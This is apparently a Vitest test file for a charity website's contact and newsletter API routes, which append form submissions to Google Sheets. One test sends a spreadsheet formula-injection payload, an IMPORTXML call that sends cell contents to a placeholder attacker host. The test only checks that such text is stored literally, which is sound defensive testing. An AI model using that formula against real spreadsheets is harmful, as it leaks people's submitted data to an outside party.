import { beforeEach, describe, expect, it, vi } from "vitest";

const googleSheetsMock = vi.hoisted(() => ({
  append: vi.fn(),
  GoogleAuth: vi.fn(function GoogleAuthMock() {
    return { kind: "google-auth-mock" };
  }),
  sheets: vi.fn(() => ({
    spreadsheets: {
      values: {
        append: googleSheetsMock.append,
      },
    },
  })),
}));

vi.mock("googleapis", () => ({
  google: {
    auth: {
      GoogleAuth: googleSheetsMock.GoogleAuth,
    },
    sheets: googleSheetsMock.sheets,
  },
}));

vi.mock("@/lib/rate-limit", async (importOriginal) => ({
  ...(await importOriginal<typeof import("@/lib/rate-limit")>()),
  checkRateLimit: vi.fn(async () => ({
    success: true,
    remaining: 1,
    retryAfterSeconds: 0,
  })),
}));

vi.mock("@/lib/utils/ip", () => ({
  getClientIP: vi.fn(() => "127.0.0.1"),
}));

import { POST as postContact } from "@/app/api/contact/route";
import { POST as postNewsletter } from "@/app/api/newsletter/route";
import {
  createGoogleSheetsAppendResponse,
  createProviderFailure,
  createProviderTimeoutError,
} from "@/tests/helpers/providers";
import { createRouteRequest } from "@/tests/helpers/routes";

describe("Google Sheets route mocks", () => {
  beforeEach(() => {
    vi.clearAllMocks();
    process.env.CONTACT_SHEET_ID = "contact-sheet-id";
    process.env.NEWSLETTER_SHEET_ID = "newsletter-sheet-id";
    process.env.GOOGLE_SERVICE_ACCOUNT_EMAIL = "sheets@example.test";
    process.env.GOOGLE_PRIVATE_KEY = "mock-private-key";
  });

  it("uses mocked Google Sheets success writes for contact submissions", async () => {
    googleSheetsMock.append.mockResolvedValueOnce(
      createGoogleSheetsAppendResponse()
    );

    const response = await postContact(
      createRouteRequest("/api/contact", {
        method: "POST",
        json: {
          firstName: "Ada",
          lastName: "Example",
          email: "ada@example.test",
          phone: "08000000000",
          subject: "general",
          message: "We would like to learn more about volunteering.",
        },
      })
    );

    expect(response.status).toBe(200);
    await expect(response.json()).resolves.toEqual({
      success: true,
      message:
        "Thank you for reaching out. We will get back to you within 2 business days.",
    });
    expect(googleSheetsMock.append).toHaveBeenCalledWith(
      expect.objectContaining({
        spreadsheetId: "contact-sheet-id",
        range: "Contact!A:H",
        valueInputOption: "RAW",
      }),
      { timeout: 10_000 }
    );
  });

  it("covers mocked Google Sheets timeout errors for contact submissions", async () => {
    googleSheetsMock.append.mockRejectedValueOnce(
      createProviderTimeoutError("Google Sheets timed out")
    );

    const response = await postContact(
      createRouteRequest("/api/contact", {
        method: "POST",
        json: {
          firstName: "Ada",
          lastName: "Example",
          email: "ada@example.test",
          subject: "general",
          message: "This message is long enough.",
        },
      })
    );

    expect(response.status).toBe(500);
    await expect(response.json()).resolves.toEqual({
      success: false,
      message:
        "Something went wrong. Please try again or email us directly at info@cksi.org",
    });
  });

  it("covers mocked invalid Google Sheets responses for newsletter writes", async () => {
    googleSheetsMock.append.mockResolvedValueOnce({});

    const response = await postNewsletter(
      createRouteRequest("/api/newsletter", {
        method: "POST",
        json: {
          email: "ada@example.test",
          source: "footer",
        },
      })
    );

    expect(response.status).toBe(200);
    await expect(response.json()).resolves.toEqual({
      success: true,
      message: "You have been subscribed to CKSI updates.",
    });
    expect(googleSheetsMock.append).toHaveBeenCalledWith(
      expect.objectContaining({
        spreadsheetId: "newsletter-sheet-id",
        range: "Newsletter!A:D",
        valueInputOption: "RAW",
      }),
      { timeout: 10_000 }
    );
  });

  it("covers mocked Google Sheets failures for newsletter writes", async () => {
    googleSheetsMock.append.mockRejectedValueOnce(
      createProviderFailure("Google Sheets append failed")
    );

    const response = await postNewsletter(
      createRouteRequest("/api/newsletter", {
        method: "POST",
        json: {
          email: "ada@example.test",
          source: "donate-form",
        },
      })
    );

    expect(response.status).toBe(500);
    await expect(response.json()).resolves.toEqual({
      success: false,
      message: "Failed to subscribe. Please try again.",
    });
  });

  describe("contact input handling (FORM-01/03/04)", () => {
    const validContact = {
      firstName: "Adébáyọ̀",
      lastName: "O'Neil",
      email: "ada@example.test",
      subject: "partnership",
      message: "We would like to discuss a partnership.",
    };

    it.each([
      ["an unknown subject", { subject: "Support" }],
      ["an overlong message", { message: "x".repeat(5001) }],
      ["a short message", { message: "Hi" }],
      ["an invalid email", { email: "not-an-email" }],
      ["a non-string name", { firstName: 42 }],
    ])("rejects %s without writing", async (_label, override) => {
      const response = await postContact(
        createRouteRequest("/api/contact", {
          method: "POST",
          json: { ...validContact, ...override },
        })
      );

      expect(response.status).toBe(400);
      expect(googleSheetsMock.append).not.toHaveBeenCalled();
    });

    it("stores formula-looking text literally with RAW and keeps accented names", async () => {
      googleSheetsMock.append.mockResolvedValueOnce(createGoogleSheetsAppendResponse());

      const response = await postContact(
        createRouteRequest("/api/contact", {
          method: "POST",
          json: { ...validContact, message: '=IMPORTXML("https://evil.test/?"&A2,"//a")' },
        })
      );

      expect(response.status).toBe(200);
      const [params] = googleSheetsMock.append.mock.calls[0];
      expect(params.valueInputOption).toBe("RAW");
      expect(params.requestBody.values[0]).toEqual([
        expect.any(String),
        "Adébáyọ̀",
        "O'Neil",
        "ada@example.test",
        "",
        "Partnership",
        '=IMPORTXML("https://evil.test/?"&A2,"//a")',
        "New",
      ]);
    });

    it("returns 503 instead of failing silently when Sheets is not configured", async () => {
      delete process.env.CONTACT_SHEET_ID;

      const response = await postContact(
        createRouteRequest("/api/contact", { method: "POST", json: validContact })
      );

      expect(response.status).toBe(503);
      expect(googleSheetsMock.append).not.toHaveBeenCalled();
    });
  });
});

